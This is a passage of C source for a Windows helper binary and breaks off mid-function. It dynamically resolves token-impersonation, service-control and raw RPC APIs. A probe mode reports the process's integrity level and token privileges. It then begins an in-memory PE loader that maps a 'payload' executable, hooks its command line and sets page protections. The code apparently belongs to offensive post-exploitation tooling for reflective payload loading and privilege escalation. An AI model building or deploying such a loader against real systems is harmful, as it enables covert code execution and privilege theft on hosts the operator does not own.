#include "helper_common.h"

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <fcntl.h>
#include <io.h>
#include <stdarg.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#if defined(_WIN64)
#define EXPECTED_MACHINE IMAGE_FILE_MACHINE_AMD64
#define EXPECTED_OPT_MAGIC IMAGE_NT_OPTIONAL_HDR64_MAGIC
#define PLATFORM_STR "windows-x86_64-64"
#else
#define EXPECTED_MACHINE IMAGE_FILE_MACHINE_I386
#define EXPECTED_OPT_MAGIC IMAGE_NT_OPTIONAL_HDR32_MAGIC
#define PLATFORM_STR "windows-x86-32"
#endif

#ifndef PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE
#define PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE 0x00020016u
#endif

#ifndef PROC_THREAD_ATTRIBUTE_HANDLE_LIST
#define PROC_THREAD_ATTRIBUTE_HANDLE_LIST 0x00020002u
#endif

#ifndef EXTENDED_STARTUPINFO_PRESENT
#define EXTENDED_STARTUPINFO_PRESENT 0x00080000u
#endif

#ifndef CREATE_NO_WINDOW
#define CREATE_NO_WINDOW 0x08000000u
#endif

#ifndef TokenIntegrityLevel
#define TokenIntegrityLevel 25
#endif

#ifndef TokenElevation
#define TokenElevation 20
#endif

#ifndef SE_PRIVILEGE_ENABLED_BY_DEFAULT
#define SE_PRIVILEGE_ENABLED_BY_DEFAULT 0x00000001u
#endif

#ifndef IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT
#define IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT 13
#endif

/* ---------- Endian & bounds helpers ---------- */

static inline int range_ok(uint64_t off, uint64_t len, uint64_t total) {
    return off <= total && len <= total - off;
}

static inline uint16_t rd_le16(const uint8_t *p) {
    return (uint16_t)((uint16_t)p[0] | ((uint16_t)p[1] << 8));
}

static inline uint32_t rd_le32(const uint8_t *p) {
    return (uint32_t)p[0] |
           ((uint32_t)p[1] << 8) |
           ((uint32_t)p[2] << 16) |
           ((uint32_t)p[3] << 24);
}

static inline uint64_t rd_le64(const uint8_t *p) {
    return (uint64_t)rd_le32(p) | ((uint64_t)rd_le32(p + 4) << 32);
}

static inline void wr_le32(uint8_t *p, uint32_t v) {
    p[0] = (uint8_t)(v & 0xffu);
    p[1] = (uint8_t)((v >> 8) & 0xffu);
    p[2] = (uint8_t)((v >> 16) & 0xffu);
    p[3] = (uint8_t)((v >> 24) & 0xffu);
}

static inline void wr_le64(uint8_t *p, uint64_t v) {
    wr_le32(p, (uint32_t)(v & 0xffffffffu));
    wr_le32(p + 4, (uint32_t)((v >> 32) & 0xffffffffu));
}

static int cstr_rva_ok(const uint8_t *base, uint32_t image_size, uint32_t rva, const char **out_str) {
    if (rva == 0 || rva >= image_size) {
        return 0;
    }
    const uint8_t *p = base + rva;
    uint32_t max_len = image_size - rva;
    const void *nul = memchr(p, '\0', (size_t)max_len);
    if (!nul) {
        return 0;
    }
    if (out_str) {
        *out_str = (const char *)p;
    }
    return 1;
}

static int ascii_icmp(const char *a, const char *b) {
    while (*a && *b) {
        unsigned char ca = (unsigned char)*a;
        unsigned char cb = (unsigned char)*b;
        if (ca >= 'A' && ca <= 'Z') ca = (unsigned char)(ca - 'A' + 'a');
        if (cb >= 'A' && cb <= 'Z') cb = (unsigned char)(cb - 'A' + 'a');
        if (ca != cb) return (int)ca - (int)cb;
        a++;
        b++;
    }
    return (int)(unsigned char)*a - (int)(unsigned char)*b;
}

static int ascii_istarts_with(const char *s, const char *prefix) {
    while (*prefix) {
        unsigned char ca = (unsigned char)*s;
        unsigned char cb = (unsigned char)*prefix;
        if (!ca) return 0;
        if (ca >= 'A' && ca <= 'Z') ca = (unsigned char)(ca - 'A' + 'a');
        if (cb >= 'A' && cb <= 'Z') cb = (unsigned char)(cb - 'A' + 'a');
        if (ca != cb) return 0;
        s++;
        prefix++;
    }
    return 1;
}

static const IMAGE_DATA_DIRECTORY *get_data_dir(const IMAGE_NT_HEADERS *nt, DWORD idx) {
    if (idx >= IMAGE_NUMBEROF_DIRECTORY_ENTRIES) {
        return NULL;
    }
    if (nt->OptionalHeader.NumberOfRvaAndSizes <= idx) {
        return NULL;
    }
    uint64_t min_opt = (uint64_t)offsetof(IMAGE_OPTIONAL_HEADER, DataDirectory) +
                       ((uint64_t)idx + 1u) * (uint64_t)sizeof(IMAGE_DATA_DIRECTORY);
    if ((uint64_t)nt->FileHeader.SizeOfOptionalHeader < min_opt) {
        return NULL;
    }
    return &nt->OptionalHeader.DataDirectory[idx];
}

static int read_exact(uint8_t *dst, size_t len) {
    size_t done = 0;
    while (done < len) {
        size_t chunk = len - done;
        if (chunk > 0x100000u) chunk = 0x100000u;
        int n = _read(_fileno(stdin), dst + done, (unsigned int)chunk);
        if (n <= 0) return -1;
        done += (size_t)n;
    }
    return 0;
}

static int write_exact_fd(int fd, const uint8_t *src, size_t len) {
    size_t done = 0;
    while (done < len) {
        size_t chunk = len - done;
        if (chunk > 0x100000u) chunk = 0x100000u;
        int n = _write(fd, src + done, (unsigned int)chunk);
        if (n <= 0) return -1;
        done += (size_t)n;
    }
    return 0;
}

/* ---------- Dynamic Win32 API resolution (zero extra link libs) ---------- */

typedef struct {
    DWORD SizeOfStruct;
    PVOID lpReserved;
    PVOID lpReserved2;
    PVOID lpReserved3;
    HANDLE StdInput;
    HANDLE StdOutput;
    HANDLE StdError;
} hlp_startupinfoex_head_t;

typedef struct {
    STARTUPINFOW StartupInfo;
    PVOID lpAttributeList;
} hlp_startupinfoexw_t;

typedef struct {
    DWORD dwOSVersionInfoSize;
    DWORD dwMajorVersion;
    DWORD dwMinorVersion;
    DWORD dwBuildNumber;
    DWORD dwPlatformId;
    WCHAR szCSDVersion[128];
} hlp_osversioninfow_t;

typedef struct {
    DWORD grAttrs;
    DWORD rvaDLLName;
    DWORD rvaHmod;
    DWORD rvaIAT;
    DWORD rvaINT;
    DWORD rvaBoundIAT;
    DWORD rvaUnloadIAT;
    DWORD dwTimeStamp;
} hlp_delay_descr_t;

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR Buffer;
} hlp_unicode_string_t;

typedef LONG (NTAPI *fn_RtlGetVersion_t)(hlp_osversioninfow_t *);
#if defined(_WIN64)
typedef BOOLEAN (NTAPI *fn_RtlAddFunctionTable_t)(PRUNTIME_FUNCTION, DWORD, DWORD64);
typedef BOOLEAN (NTAPI *fn_RtlDeleteFunctionTable_t)(PRUNTIME_FUNCTION);
#endif

typedef BOOL (WINAPI *fn_OpenProcessToken_t)(HANDLE, DWORD, PHANDLE);
typedef BOOL (WINAPI *fn_OpenThreadToken_t)(HANDLE, DWORD, BOOL, PHANDLE);
typedef BOOL (WINAPI *fn_DuplicateTokenEx_t)(HANDLE, DWORD, LPSECURITY_ATTRIBUTES, SECURITY_IMPERSONATION_LEVEL, TOKEN_TYPE, PHANDLE);
typedef BOOL (WINAPI *fn_LookupPrivilegeValueA_t)(LPCSTR, LPCSTR, PLUID);
typedef BOOL (WINAPI *fn_LookupPrivilegeNameA_t)(LPCSTR, PLUID, LPSTR, LPDWORD);
typedef BOOL (WINAPI *fn_AdjustTokenPrivileges_t)(HANDLE, BOOL, PTOKEN_PRIVILEGES, DWORD, PTOKEN_PRIVILEGES, PDWORD);
typedef BOOL (WINAPI *fn_GetTokenInformation_t)(HANDLE, TOKEN_INFORMATION_CLASS, LPVOID, DWORD, PDWORD);
typedef BOOL (WINAPI *fn_ConvertSidToStringSidW_t)(PSID, LPWSTR *);
typedef BOOL (WINAPI *fn_ConvertStringSecurityDescriptorToSecurityDescriptorW_t)(LPCWSTR, DWORD, PSECURITY_DESCRIPTOR *, PULONG);
typedef BOOL (WINAPI *fn_ImpersonateNamedPipeClient_t)(HANDLE);
typedef BOOL (WINAPI *fn_RevertToSelf_t)(void);
typedef BOOL (WINAPI *fn_SetThreadToken_t)(PHANDLE, HANDLE);
typedef SC_HANDLE (WINAPI *fn_OpenSCManagerA_t)(LPCSTR, LPCSTR, DWORD);
typedef SC_HANDLE (WINAPI *fn_OpenServiceA_t)(SC_HANDLE, LPCSTR, DWORD);
typedef BOOL (WINAPI *fn_QueryServiceStatusEx_t)(SC_HANDLE, SC_STATUS_TYPE, LPBYTE, DWORD, LPDWORD);
typedef BOOL (WINAPI *fn_CloseServiceHandle_t)(SC_HANDLE);
typedef BOOL (WINAPI *fn_CreateProcessWithTokenW_t)(HANDLE, DWORD, LPCWSTR, LPWSTR, DWORD, LPVOID, LPCWSTR, LPSTARTUPINFOW, LPPROCESS_INFORMATION);
typedef BOOL (WINAPI *fn_CreateProcessAsUserW_t)(HANDLE, LPCWSTR, LPWSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCWSTR, LPSTARTUPINFOW, LPPROCESS_INFORMATION);

typedef HRESULT (WINAPI *fn_CreatePseudoConsole_t)(COORD, HANDLE, HANDLE, DWORD, HANDLE *);
typedef HRESULT (WINAPI *fn_ResizePseudoConsole_t)(HANDLE, COORD);
typedef void (WINAPI *fn_ClosePseudoConsole_t)(HANDLE);
typedef BOOL (WINAPI *fn_InitializeProcThreadAttributeList_t)(PVOID, DWORD, DWORD, PSIZE_T);
typedef BOOL (WINAPI *fn_UpdateProcThreadAttribute_t)(PVOID, DWORD, DWORD_PTR, PVOID, SIZE_T, PVOID, PSIZE_T);
typedef void (WINAPI *fn_DeleteProcThreadAttributeList_t)(PVOID);
typedef ULONGLONG (WINAPI *fn_GetTickCount64_t)(void);
typedef BOOL (WINAPI *fn_CancelSynchronousIo_t)(HANDLE);

typedef LONG (WINAPI *fn_RpcStringBindingComposeW_t)(const WCHAR *, const WCHAR *, const WCHAR *, const WCHAR *, const WCHAR *, WCHAR **);
typedef LONG (WINAPI *fn_RpcBindingFromStringBindingW_t)(const WCHAR *, PVOID *);
typedef LONG (WINAPI *fn_RpcBindingFree_t)(PVOID *);
typedef LONG (WINAPI *fn_RpcStringFreeW_t)(WCHAR **);
typedef LONG (WINAPI *fn_RpcBindingSetAuthInfoW_t)(PVOID, const WCHAR *, DWORD, DWORD, PVOID, DWORD);
typedef LONG (WINAPI *fn_RpcBindingSetOption_t)(PVOID, DWORD, ULONG_PTR);
typedef PVOID (CDECL *fn_NdrClientCall2_t)(PVOID, PVOID, ...);

static struct {
    int inited;
    HMODULE advapi32;
    HMODULE rpcrt4;
    HMODULE ntdll;
    HMODULE kernel32;

    fn_RtlGetVersion_t RtlGetVersion;
#if defined(_WIN64)
    fn_RtlAddFunctionTable_t RtlAddFunctionTable;
    fn_RtlDeleteFunctionTable_t RtlDeleteFunctionTable;
#endif

    fn_OpenProcessToken_t OpenProcessToken;
    fn_OpenThreadToken_t OpenThreadToken;
    fn_DuplicateTokenEx_t DuplicateTokenEx;
    fn_LookupPrivilegeValueA_t LookupPrivilegeValueA;
    fn_LookupPrivilegeNameA_t LookupPrivilegeNameA;
    fn_AdjustTokenPrivileges_t AdjustTokenPrivileges;
    fn_GetTokenInformation_t GetTokenInformation;
    fn_ConvertSidToStringSidW_t ConvertSidToStringSidW;
    fn_ConvertStringSecurityDescriptorToSecurityDescriptorW_t ConvertStringSecurityDescriptorToSecurityDescriptorW;
    fn_ImpersonateNamedPipeClient_t ImpersonateNamedPipeClient;
    fn_RevertToSelf_t RevertToSelf;
    fn_SetThreadToken_t SetThreadToken;
    fn_OpenSCManagerA_t OpenSCManagerA;
    fn_OpenServiceA_t OpenServiceA;
    fn_QueryServiceStatusEx_t QueryServiceStatusEx;
    fn_CloseServiceHandle_t CloseServiceHandle;
    fn_CreateProcessWithTokenW_t CreateProcessWithTokenW;
    fn_CreateProcessAsUserW_t CreateProcessAsUserW;

    fn_CreatePseudoConsole_t CreatePseudoConsole;
    fn_ResizePseudoConsole_t ResizePseudoConsole;
    fn_ClosePseudoConsole_t ClosePseudoConsole;
    fn_InitializeProcThreadAttributeList_t InitializeProcThreadAttributeList;
    fn_UpdateProcThreadAttribute_t UpdateProcThreadAttribute;
    fn_DeleteProcThreadAttributeList_t DeleteProcThreadAttributeList;
    fn_GetTickCount64_t GetTickCount64;
    fn_CancelSynchronousIo_t CancelSynchronousIo;

    fn_RpcStringBindingComposeW_t RpcStringBindingComposeW;
    fn_RpcBindingFromStringBindingW_t RpcBindingFromStringBindingW;
    fn_RpcBindingFree_t RpcBindingFree;
    fn_RpcStringFreeW_t RpcStringFreeW;
    fn_RpcBindingSetAuthInfoW_t RpcBindingSetAuthInfoW;
    fn_RpcBindingSetOption_t RpcBindingSetOption;
    fn_NdrClientCall2_t NdrClientCall2;
} g_api;

static void init_win_apis(void) {
    if (g_api.inited) return;
    g_api.inited = 1;
    g_api.kernel32 = GetModuleHandleA("kernel32.dll");
    g_api.ntdll = GetModuleHandleA("ntdll.dll");
    g_api.advapi32 = LoadLibraryA("advapi32.dll");
    g_api.rpcrt4 = LoadLibraryA("rpcrt4.dll");

    if (g_api.ntdll) {
        g_api.RtlGetVersion = (fn_RtlGetVersion_t)(uintptr_t)GetProcAddress(g_api.ntdll, "RtlGetVersion");
#if defined(_WIN64)
        g_api.RtlAddFunctionTable = (fn_RtlAddFunctionTable_t)(uintptr_t)GetProcAddress(g_api.ntdll, "RtlAddFunctionTable");
        g_api.RtlDeleteFunctionTable = (fn_RtlDeleteFunctionTable_t)(uintptr_t)GetProcAddress(g_api.ntdll, "RtlDeleteFunctionTable");
#endif
    }
    if (g_api.kernel32) {
#if defined(_WIN64)
        if (!g_api.RtlAddFunctionTable) {
            g_api.RtlAddFunctionTable = (fn_RtlAddFunctionTable_t)(uintptr_t)GetProcAddress(g_api.kernel32, "RtlAddFunctionTable");
        }
        if (!g_api.RtlDeleteFunctionTable) {
            g_api.RtlDeleteFunctionTable = (fn_RtlDeleteFunctionTable_t)(uintptr_t)GetProcAddress(g_api.kernel32, "RtlDeleteFunctionTable");
        }
#endif
        g_api.CreatePseudoConsole = (fn_CreatePseudoConsole_t)(uintptr_t)GetProcAddress(g_api.kernel32, "CreatePseudoConsole");
        g_api.ResizePseudoConsole = (fn_ResizePseudoConsole_t)(uintptr_t)GetProcAddress(g_api.kernel32, "ResizePseudoConsole");
        g_api.ClosePseudoConsole = (fn_ClosePseudoConsole_t)(uintptr_t)GetProcAddress(g_api.kernel32, "ClosePseudoConsole");
        g_api.InitializeProcThreadAttributeList = (fn_InitializeProcThreadAttributeList_t)(uintptr_t)GetProcAddress(g_api.kernel32, "InitializeProcThreadAttributeList");
        g_api.UpdateProcThreadAttribute = (fn_UpdateProcThreadAttribute_t)(uintptr_t)GetProcAddress(g_api.kernel32, "UpdateProcThreadAttribute");
        g_api.DeleteProcThreadAttributeList = (fn_DeleteProcThreadAttributeList_t)(uintptr_t)GetProcAddress(g_api.kernel32, "DeleteProcThreadAttributeList");
        g_api.GetTickCount64 = (fn_GetTickCount64_t)(uintptr_t)GetProcAddress(g_api.kernel32, "GetTickCount64");
        g_api.CancelSynchronousIo = (fn_CancelSynchronousIo_t)(uintptr_t)GetProcAddress(g_api.kernel32, "CancelSynchronousIo");
    }
    if (g_api.advapi32) {
        g_api.OpenProcessToken = (fn_OpenProcessToken_t)(uintptr_t)GetProcAddress(g_api.advapi32, "OpenProcessToken");
        g_api.OpenThreadToken = (fn_OpenThreadToken_t)(uintptr_t)GetProcAddress(g_api.advapi32, "OpenThreadToken");
        g_api.DuplicateTokenEx = (fn_DuplicateTokenEx_t)(uintptr_t)GetProcAddress(g_api.advapi32, "DuplicateTokenEx");
        g_api.LookupPrivilegeValueA = (fn_LookupPrivilegeValueA_t)(uintptr_t)GetProcAddress(g_api.advapi32, "LookupPrivilegeValueA");
        g_api.LookupPrivilegeNameA = (fn_LookupPrivilegeNameA_t)(uintptr_t)GetProcAddress(g_api.advapi32, "LookupPrivilegeNameA");
        g_api.AdjustTokenPrivileges = (fn_AdjustTokenPrivileges_t)(uintptr_t)GetProcAddress(g_api.advapi32, "AdjustTokenPrivileges");
        g_api.GetTokenInformation = (fn_GetTokenInformation_t)(uintptr_t)GetProcAddress(g_api.advapi32, "GetTokenInformation");
        g_api.ConvertSidToStringSidW = (fn_ConvertSidToStringSidW_t)(uintptr_t)GetProcAddress(g_api.advapi32, "ConvertSidToStringSidW");
        g_api.ConvertStringSecurityDescriptorToSecurityDescriptorW =
            (fn_ConvertStringSecurityDescriptorToSecurityDescriptorW_t)(uintptr_t)GetProcAddress(g_api.advapi32, "ConvertStringSecurityDescriptorToSecurityDescriptorW");
        g_api.ImpersonateNamedPipeClient = (fn_ImpersonateNamedPipeClient_t)(uintptr_t)GetProcAddress(g_api.advapi32, "ImpersonateNamedPipeClient");
        g_api.RevertToSelf = (fn_RevertToSelf_t)(uintptr_t)GetProcAddress(g_api.advapi32, "RevertToSelf");
        g_api.SetThreadToken = (fn_SetThreadToken_t)(uintptr_t)GetProcAddress(g_api.advapi32, "SetThreadToken");
        g_api.OpenSCManagerA = (fn_OpenSCManagerA_t)(uintptr_t)GetProcAddress(g_api.advapi32, "OpenSCManagerA");
        g_api.OpenServiceA = (fn_OpenServiceA_t)(uintptr_t)GetProcAddress(g_api.advapi32, "OpenServiceA");
        g_api.QueryServiceStatusEx = (fn_QueryServiceStatusEx_t)(uintptr_t)GetProcAddress(g_api.advapi32, "QueryServiceStatusEx");
        g_api.CloseServiceHandle = (fn_CloseServiceHandle_t)(uintptr_t)GetProcAddress(g_api.advapi32, "CloseServiceHandle");
        g_api.CreateProcessWithTokenW = (fn_CreateProcessWithTokenW_t)(uintptr_t)GetProcAddress(g_api.advapi32, "CreateProcessWithTokenW");
        g_api.CreateProcessAsUserW = (fn_CreateProcessAsUserW_t)(uintptr_t)GetProcAddress(g_api.advapi32, "CreateProcessAsUserW");
    }
    if (g_api.rpcrt4) {
        g_api.RpcStringBindingComposeW = (fn_RpcStringBindingComposeW_t)(uintptr_t)GetProcAddress(g_api.rpcrt4, "RpcStringBindingComposeW");
        g_api.RpcBindingFromStringBindingW = (fn_RpcBindingFromStringBindingW_t)(uintptr_t)GetProcAddress(g_api.rpcrt4, "RpcBindingFromStringBindingW");
        g_api.RpcBindingFree = (fn_RpcBindingFree_t)(uintptr_t)GetProcAddress(g_api.rpcrt4, "RpcBindingFree");
        g_api.RpcStringFreeW = (fn_RpcStringFreeW_t)(uintptr_t)GetProcAddress(g_api.rpcrt4, "RpcStringFreeW");
        g_api.RpcBindingSetAuthInfoW = (fn_RpcBindingSetAuthInfoW_t)(uintptr_t)GetProcAddress(g_api.rpcrt4, "RpcBindingSetAuthInfoW");
        g_api.RpcBindingSetOption = (fn_RpcBindingSetOption_t)(uintptr_t)GetProcAddress(g_api.rpcrt4, "RpcBindingSetOption");
        g_api.NdrClientCall2 = (fn_NdrClientCall2_t)(uintptr_t)GetProcAddress(g_api.rpcrt4, "NdrClientCall2");
    }
}

static uint64_t now_tick_ms(void) {
    if (g_api.GetTickCount64) {
        return (uint64_t)g_api.GetTickCount64();
    }
    return (uint64_t)GetTickCount();
}

static int64_t now_unix_ms(void) {
    FILETIME ft;
    GetSystemTimeAsFileTime(&ft);
    uint64_t ticks = ((uint64_t)ft.dwHighDateTime << 32) | (uint64_t)ft.dwLowDateTime;
    const uint64_t unix_epoch_ticks = 116444736000000000ULL;
    if (ticks < unix_epoch_ticks) return 0;
    return (int64_t)((ticks - unix_epoch_ticks) / 10000ULL);
}

static WCHAR *utf8_to_wide(const char *s, int *out_wchars) {
    if (!s) s = "";
    int needed = MultiByteToWideChar(CP_UTF8, 0, s, -1, NULL, 0);
    if (needed <= 0) {
        needed = MultiByteToWideChar(CP_ACP, 0, s, -1, NULL, 0);
        if (needed <= 0) return NULL;
        WCHAR *w = (WCHAR *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, (size_t)needed * sizeof(WCHAR));
        if (!w) return NULL;
        MultiByteToWideChar(CP_ACP, 0, s, -1, w, needed);
        if (out_wchars) *out_wchars = needed;
        return w;
    }
    WCHAR *w = (WCHAR *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, (size_t)needed * sizeof(WCHAR));
    if (!w) return NULL;
    MultiByteToWideChar(CP_UTF8, 0, s, -1, w, needed);
    if (out_wchars) *out_wchars = needed;
    return w;
}

/* ---------- HLP_MODE_PROBE ---------- */

static int run_probe(void) {
    init_win_apis();
    DWORD win_build = 0;
    if (g_api.RtlGetVersion) {
        hlp_osversioninfow_t ovi;
        ZeroMemory(&ovi, sizeof(ovi));
        ovi.dwOSVersionInfoSize = sizeof(ovi);
        if (g_api.RtlGetVersion(&ovi) == 0) {
            win_build = ovi.dwBuildNumber;
        }
    }

    const char *integrity = "Unknown";
    char privs_buf[8192];
    size_t privs_pos = 0;
    privs_buf[0] = '\0';

    HANDLE tok = NULL;
    if (g_api.OpenProcessToken && g_api.GetTokenInformation &&
        g_api.OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) {
        DWORD need = 0;
        g_api.GetTokenInformation(tok, (TOKEN_INFORMATION_CLASS)TokenIntegrityLevel, NULL, 0, &need);
        if (need > 0 && need <= 4096) {
            uint8_t *ibuf = (uint8_t *)malloc(need);
            if (ibuf && g_api.GetTokenInformation(tok, (TOKEN_INFORMATION_CLASS)TokenIntegrityLevel, ibuf, need, &need)) {
                TOKEN_MANDATORY_LABEL *tml = (TOKEN_MANDATORY_LABEL *)ibuf;
                if (tml->Label.Sid) {
                    const uint8_t *sid_bytes = (const uint8_t *)tml->Label.Sid;
                    uint8_t sub_cnt = sid_bytes[1];
                    if (sub_cnt > 0 && sub_cnt <= 15) {
                        DWORD rid = rd_le32(sid_bytes + 8 + ((size_t)(sub_cnt - 1u) * 4u));
                        if (rid < 0x1000u) integrity = "Untrusted";
                        else if (rid < 0x2000u) integrity = "Low";
                        else if (rid < 0x3000u) integrity = "Medium";
                        else if (rid < 0x4000u) integrity = "High";
                        else integrity = "System";
                    }
                }
            }
            free(ibuf);
        }

        need = 0;
        g_api.GetTokenInformation(tok, TokenPrivileges, NULL, 0, &need);
        if (need > 0 && need <= 65536 && g_api.LookupPrivilegeNameA) {
            uint8_t *pbuf = (uint8_t *)malloc(need);
            if (pbuf && g_api.GetTokenInformation(tok, TokenPrivileges, pbuf, need, &need)) {
                TOKEN_PRIVILEGES *tp = (TOKEN_PRIVILEGES *)pbuf;
                for (DWORD i = 0; i < tp->PrivilegeCount; i++) {
                    char pname[256];
                    DWORD plen = (DWORD)sizeof(pname);
                    if (g_api.LookupPrivilegeNameA(NULL, &tp->Privileges[i].Luid, pname, &plen)) {
                        int enabled = (tp->Privileges[i].Attributes & (SE_PRIVILEGE_ENABLED | SE_PRIVILEGE_ENABLED_BY_DEFAULT)) != 0;
                        int n = snprintf(
                            privs_buf + privs_pos,
                            sizeof(privs_buf) - privs_pos,
                            "%s%s:%s",
                            privs_pos > 0 ? "," : "",
                            pname,
                            enabled ? "Enabled" : "Disabled");
                        if (n > 0 && (size_t)n < sizeof(privs_buf) - privs_pos) {
                            privs_pos += (size_t)n;
                        } else {
                            break;
                        }
                    }
                }
            }
            free(pbuf);
        }
        CloseHandle(tok);
    }

    if (privs_buf[0] == '\0') {
        snprintf(privs_buf, sizeof(privs_buf), "none");
    }

    fprintf(stdout, "HELPER_OK platform=%s pid=%lu win_build=%lu integrity_level=%s token_privileges=%s\n",
            PLATFORM_STR,
            GetCurrentProcessId(),
            win_build,
            integrity,
            privs_buf);
    fflush(stdout);
    return 0;
}

/* ---------- PE Loader (A3: .pdata, static TLS, Delay-Import, Cmdline, Strict W^X) ---------- */

static char *g_pe_cmd_a = NULL;
static WCHAR *g_pe_cmd_w = NULL;

static LPSTR WINAPI hook_GetCommandLineA(void) {
    return g_pe_cmd_a ? g_pe_cmd_a : GetCommandLineA();
}

static LPWSTR WINAPI hook_GetCommandLineW(void) {
    return g_pe_cmd_w ? g_pe_cmd_w : GetCommandLineW();
}

static int is_cmdline_host_dll(const char *dll_name) {
    if (!dll_name) return 0;
    if (ascii_icmp(dll_name, "kernel32.dll") == 0 ||
        ascii_icmp(dll_name, "kernelbase.dll") == 0 ||
        ascii_istarts_with(dll_name, "api-ms-win-core-processenvironment-")) {
        return 1;
    }
    return 0;
}

static DWORD section_protect(DWORD ch, int strict_wx, int *out_degraded) {
    int r = (ch & IMAGE_SCN_MEM_READ) != 0;
    int w = (ch & IMAGE_SCN_MEM_WRITE) != 0;
    int x = (ch & IMAGE_SCN_MEM_EXECUTE) != 0;
    if (x) {
        if (w) {
            if (strict_wx) {
                return PAGE_EXECUTE_READ;
            }
            if (out_degraded) *out_degraded = 1;
            return PAGE_EXECUTE_READWRITE;
        }
        if (r) return PAGE_EXECUTE_READ;
        return PAGE_EXECUTE;
    }
    if (w) return PAGE_READWRITE;
    if (r) return PAGE_READONLY;
    return PAGE_NOACCESS;
}

static int resolve_export_by_name(
    uint8_t *base,
    DWORD size_of_image,
    const IMAGE_DATA_DIRECTORY *exp_dir,
    const char *name,
    FARPROC *out_fn,
    const char **out_err_code,
    const char **out_err_msg) {
    *out_fn = NULL;
    if (!exp_dir || exp_dir->VirtualAddress == 0 || exp_dir->Size < sizeof(IMAGE_EXPORT_DIRECTORY)) {
        *out_err_code = "pe_export_not_found";
        *out_err_msg = name;
        return -1;
    }
    if (!range_ok((uint64_t)exp_dir->VirtualAddress, (uint64_t)exp_dir->Size, (uint64_t)size_of_image)) {
        *out_err_code = "invalid_payload";
        *out_err_msg = "export directory out of bounds";
        return -2;
    }
    const IMAGE_EXPORT_DIRECTORY *exp = (const IMAGE_EXPORT_DIRECTORY *)(base + exp_dir->VirtualAddress);
    if (exp->NumberOfNames == 0 || exp->NumberOfFunctions == 0 ||
        exp->AddressOfNames == 0 || exp->AddressOfNameOrdinals == 0 || exp->AddressOfFunctions == 0) {
        *out_err_code = "pe_export_not_found";
        *out_err_msg = name;
        return -1;
    }
    uint64_t names_bytes = (uint64_t)exp->NumberOfNames * (uint64_t)sizeof(DWORD);
    uint64_t ords_bytes = (uint64_t)exp->NumberOfNames * (uint64_t)sizeof(WORD);
    uint64_t funcs_bytes = (uint64_t)exp->NumberOfFunctions * (uint64_t)sizeof(DWORD);
    if (!range_ok((uint64_t)exp->AddressOfNames, names_bytes, (uint64_t)size_of_image) ||
        !range_ok((uint64_t)exp->AddressOfNameOrdinals, ords_bytes, (uint64_t)size_of_image) ||
        !range_ok((uint64_t)exp->AddressOfFunctions, funcs_bytes, (uint64_t)size_of_image)) {
        *out_err_code = "invalid_payload";
        *out_err_msg = "export directory table arrays out of bounds";
        return -2;
    }
    const DWORD *names = (const DWORD *)(base + exp->AddressOfNames);
    const WORD *ords = (const WORD *)(base + exp->AddressOfNameOrdinals);
    const DWORD *funcs = (const DWORD *)(base + exp->AddressOfFunctions);
    uint64_t exp_start = (uint64_t)exp_dir->VirtualAddress;
    uint64_t exp_end = exp_start + (uint64_t)exp_dir->Size;
    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        const char *cur = NULL;
        if (!cstr_rva_ok(base, size_of_image, names[i], &cur)) {
            *out_err_code = "invalid_payload";
            *out_err_msg = "export symbol name out of bounds";
            return -2;
        }
        if (strcmp(cur, name) == 0) {
            WORD ord = ords[i];
            if ((DWORD)ord >= exp->NumberOfFunctions) {
                *out_err_code = "invalid_payload";
                *out_err_msg = "export ordinal out of bounds";
                return -2;
            }
            DWORD rva = funcs[ord];
            if (rva == 0 || rva >= size_of_image) {
                *out_err_code = "invalid_payload";
                *out_err_msg = "export function RVA out of bounds";
                return -2;
            }
            if ((uint64_t)rva >= exp_start && (uint64_t)rva < exp_end) {
                *out_err_code = "pe_forwarded_export_unsupported";
                *out_err_msg = name;
                return -3;
            }
            *out_fn = (FARPROC)(uintptr_t)(base + rva);
            return 0;
        }
    }
    *out_err_code = "pe_export_not_found";
    *out_err_msg = name;
    return -1;
}

static inline uint8_t *get_teb_ptr(void) {
    uint8_t *teb = NULL;
#if defined(_WIN64)
    __asm__ volatile ("movq %%gs:0x30, %0" : "=r"(teb));
#else
    __asm__ volatile ("movl %%fs:0x18, %0" : "=r"(teb));
#endif
    return teb;
}

static int resolve_iat_chain(
    uint8_t *base,
    DWORD image_size,
    const char *dll_name,
    HMODULE mod,
    uint64_t orig_rva,
    uint64_t iat_rva,
    int hook_cmdline) {
    while (1) {
        if (!range_ok(orig_rva, sizeof(IMAGE_THUNK_DATA), (uint64_t)image_size) ||
            !range_ok(iat_rva, sizeof(IMAGE_THUNK_DATA), (uint64_t)image_size)) {
            fprintf(stderr, "HLP_ERR:pe_import_failed:import thunk out of bounds in %s\n", dll_name);
            return -1;
        }
        const IMAGE_THUNK_DATA *orig = (const IMAGE_THUNK_DATA *)(base + (size_t)orig_rva);
        IMAGE_THUNK_DATA *iat = (IMAGE_THUNK_DATA *)(base + (size_t)iat_rva);
        if (orig->u1.AddressOfData == 0) {
            break;
        }
        FARPROC proc = NULL;
        if (IMAGE_SNAP_BY_ORDINAL(orig->u1.Ordinal)) {
            LPCSTR ord = (LPCSTR)(uintptr_t)IMAGE_ORDINAL(orig->u1.Ordinal);
            proc = GetProcAddress(mod, ord);
            if (!proc) {
                fprintf(stderr, "HLP_ERR:pe_import_failed:%s!#%lu\n",
                        dll_name, (unsigned long)IMAGE_ORDINAL(orig->u1.Ordinal));
                return -1;
            }
        } else {
            uint64_t ibn_rva = (uint64_t)orig->u1.AddressOfData;
            const char *sym_name = NULL;
            uint64_t name_off = ibn_rva + (uint64_t)offsetof(IMAGE_IMPORT_BY_NAME, Name);
            if (!range_ok(ibn_rva, (uint64_t)offsetof(IMAGE_IMPORT_BY_NAME, Name) + 1u, (uint64_t)image_size) ||
                name_off >= (uint64_t)image_size ||
